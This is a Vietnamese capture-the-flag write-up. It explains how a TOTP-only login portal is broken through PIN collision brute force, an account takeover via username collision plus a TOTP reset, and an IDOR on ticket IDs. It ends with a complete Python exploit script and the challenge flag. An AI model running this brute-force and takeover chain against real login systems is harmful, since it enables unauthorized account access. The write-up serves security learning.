# Dumb-factor Authentication
![image](https://hackmd.io/_uploads/Sy257FtwGx.png)
![image](https://hackmd.io/_uploads/S1Zh7FtDGg.png)
![image](https://hackmd.io/_uploads/rJy6mYFwfg.png)

### Recon
- **Brunnerne HR Portal** là cổng thông tin nhân sự nội bộ
**/login**: trang đăng nhập chỉ có duy nhất một input là PIN 6 số, không có các `username` hay `password` 
- trang chủ chứa 3 thông báo `Welcome New Employees & Celebrating 1,000 Portal Users!` (xác nhận hệ thống có hơn 1.000 người dùng đang hoạt động)
- Security Key Registration & Multi-Factor Guidelines: admin loại bỏ `username/password` và chuyển toàn bộ cơ chế login sang kiểm tra mã TOTP 6 số
- Security Advisory: Choosing Unique Usernames: ảnh báo về việc phát hiện lỗi liên quan đến va chạm `username` sau khi triển khai hệ thống đăng nhập chỉ bằng TOTP
- `/settings`: cho phép user đã đăng nhập thực hiện 2 thao tác chính:
        - `reset_totp`: sinh lại secret key và hiển thị QR code/secret key dạng base32.
        - `update_username`: cho phép tự do đổi tên tài khoản
- `/feedback`: gửi ticket phản hồi tới bộ phận HR/Security, sau khi gửi hệ thống chuyển hướng tới `/feedback/view?id=<id>`

### Vuln
#### authentication bypass qua TOTP collision
- Cơ chế: endpoint `/login` chỉ có một chỗ nhập PIN 6 chữ số từ 000000 đến 999999
→ khi không có định danh người dùng `username/email`, server sẽ so khớp PIN gửi lên với TOTP đang hoạt động của tất cả user trong hệ thống
- Xác suất va chạm: 
    - với `user ≥ 1000` hoạt động cùng lúc, trong mỗi cửa sổ 30 giây của TOTP sẽ có ít nhất `1000` mã hợp lệ
P(thành công) = 1 – (1 – 1.000 / 1.000.000)k = 1 – (0,999)
    - với `k ≈ 2.000 - 3.000 request` xác suất trúng ít nhất một phiên user hợp lệ đạt `> 90 - 95%`

#### account takeover qua username collision & reset TOTP
- cơ chế update tài khoản: endpoint `/settings`, user có thể cập nhật `username` (`action=update_username`) và đặt lại khóa TOTP (`action=reset_totp`)
- lỗ hổng logic: hệ thống không kiểm tra tính duy nhất của `username`, khi đổi tên tài khoản thành admin rồi kích hoạt `reset_totp`, backend sẽ ghi đè và gán một `base32 secret` mới cho tài khoản admin
→ lấy secret mới trả về trong mã `QR` → tính toán mã OTP hiện tại → đăng nhập lại qua `/login` để nhận session có quyền `user_id = 1`

#### IDOR trên ticket
- endpoint xem chi tiết phản hồi `/feedback/view?id=<id>` sử dụng tham số `id` tăng dần (`id=1`, `id=2`, ...)
- Khi đã lấy được session của admin thì việc duyệt qua các id ticket cho phép đọc được ticket private chứa báo cáo kiểm thử bảo mật

### Exploit
#### bruteforce TOTP collision
- Gửi các request `POST /login` với body `pin=000000`, `pin=000001`,...
- Khi server trả về `redirect (302/303)` hoặc kèm theo header `Set-Cookie: session=...` → lưu lại `session cookie`

#### đổi username và reset secret
- Dùng session cookie vừa lấy được → gửi request POST tới `/settings` với body `action=update_username&username=admin` → tiếp `action=reset_totp`
→ response trả về chuỗi URI chứa base32 secret:
`otpauth://totp/BrunnerneHR:admin?secret=7525E546SKA27FIQ&issuer=BrunnerneHR`
→ chuỗi secret key `7525E546SKA27FIQ`
![image](https://hackmd.io/_uploads/ry1nIaFPze.png)
![image](https://hackmd.io/_uploads/rJh1DaKvfg.png)
![image](https://hackmd.io/_uploads/SJb1PptDzl.png)

#### đăng nhập vào admin
- Sử dụng thuật toán TOTP (HMAC-SHA1 với epoch time / 30s) trên chuỗi base32 secret để tính mã PIN 6 số tương ứng với thời điểm hiện tại
- Gửi request `POST /login` với pin vừa tính được để tạo session với quyền admin
![image](https://hackmd.io/_uploads/rko9UTYDzl.png)

#### IDOR đọc Ticket Audit
- Dùng session của admin gửi request `GET` lần lượt tới `/feedback/view?id=1, id=2, ..., id=30`
→ tại `id=24` trả về báo cáo kiểm thử của security team chứa flag
![image](https://hackmd.io/_uploads/SyBoUTFPGg.png)

```python!
#!/usr/bin/env python3
import requests
import re
import concurrent.futures
import hmac
import hashlib
import struct
import time
import base64

BASE_URL = "https://dumb-factor-authentication-2dacfe19ddee2074-global.challs.brunnerne.xyz"

def generate_totp(secret_b32: str) -> str:
    """Sinh mã 6 số TOTP hiện tại từ Base32 Secret."""
    key = base64.b32decode(secret_b32.upper(), casefold=True)
    counter = int(time.time()) // 30
    msg = struct.pack(">Q", counter)
    h = hmac.new(key, msg, hashlib.sha1).digest()
    offset = h[-1] & 0x0F
    code = struct.unpack(">I", h[offset:offset + 4])[0] & 0x7FFFFFFF
    return f"{code % 1000000:06d}"

def bruteforce_initial_session() -> requests.Session:
    """Tận dụng va chạm TOTP để chiếm phiên người dùng bất kỳ."""
    session = requests.Session()
    print("[*] 1. Đang bruteforce mã TOTP trong cửa sổ thời gian hiện tại...")
    
    found_pin = None
    def try_pin(p):
        pin_str = f"{p:06d}"
        try:
            r = session.post(f"{BASE_URL}/login", data={"pin": pin_str}, allow_redirects=False, timeout=3)
            if r.status_code in [302, 303] or len(session.cookies) > 0:
                return pin_str
        except Exception:
            pass
        return None

    with concurrent.futures.ThreadPoolExecutor(max_workers=50) as executor:
        futures = {executor.submit(try_pin, p): p for p in range(0, 3000)}
        for f in concurrent.futures.as_completed(futures):
            res = f.result()
            if res:
                found_pin = res
                break

    if not found_pin:
        raise RuntimeError("[-] Không tìm thấy mã PIN hợp lệ, vui lòng chạy lại!")

    print(f"[+] Xác thực thành công với PIN: {found_pin}")
    return session

def scan_tickets_for_flag(session: requests.Session) -> bool:
    """Quét các ID ticket tại endpoint /feedback/view?id=<id> để tìm flag."""
    print("[*] Đang quét các ticket tại /feedback/view?id=...")
    for ticket_id in range(1, 35):
        r = session.get(f"{BASE_URL}/feedback/view?id={ticket_id}")
        if "brunner{" in r.text:
            flag_match = re.search(r"brunner\{[^}]+\}", r.text)
            if flag_match:
                print("\n" + "=" * 50)
                print(f"[!] TÌM THẤY FLAG TẠI TICKET #{ticket_id}: {flag_match.group(0)}")
                print("=" * 50)
                return True
    return False

def main():
    # Bước 1: Lấy session ban đầu qua TOTP Collision
    session = bruteforce_initial_session()

    # Bước 2: Leo quyền bằng Username Collision và Reset TOTP Secret
    target_user = "admin"
    print(f"\n[*] 2. Đổi username thành '{target_user}'...")
    session.post(f"{BASE_URL}/settings", data={"action": "update_username", "username": target_user})

    print("[*] 3. Kích hoạt Reset Key để lấy TOTP Secret mới cho admin...")
    r_reset = session.post(f"{BASE_URL}/settings", data={"action": "reset_totp"})
    secret_match = re.search(r'secret=([A-Z2-7]+)', r_reset.text)
    
    if not secret_match:
        print("[-] Không tìm thấy TOTP Secret trong phản hồi.")
        return

    admin_secret = secret_match.group(1)
    print(f"[+] Admin TOTP Secret: {admin_secret}")

    # Bước 3: Đăng nhập vào phiên Admin thực thụ
    admin_pin = generate_totp(admin_secret)
    print(f"[+] Mã PIN tính toán được: {admin_pin}")

    admin_session = requests.Session()
    r_login = admin_session.post(f"{BASE_URL}/login", data={"pin": admin_pin}, allow_redirects=True)
    
    m_user = re.search(r'<span class="navbar-user-status">([^<]+)</span>', r_login.text)
    logged_user = m_user.group(1) if m_user else "Unknown"
    print(f"[+] Đã đăng nhập với tư cách: '{logged_user}'")

    # Bước 4: Khai thác IDOR để lấy Flag
    if not scan_tickets_for_flag(admin_session):
        print("[-] Chưa tìm thấy flag trong phạm vi ticket đã quét.")

if __name__ == "__main__":
    main()

```

### Flag
```
brunner{ch1ef_duck_0ff1c3r_4ppr0v3d_th1s_fl4g}
```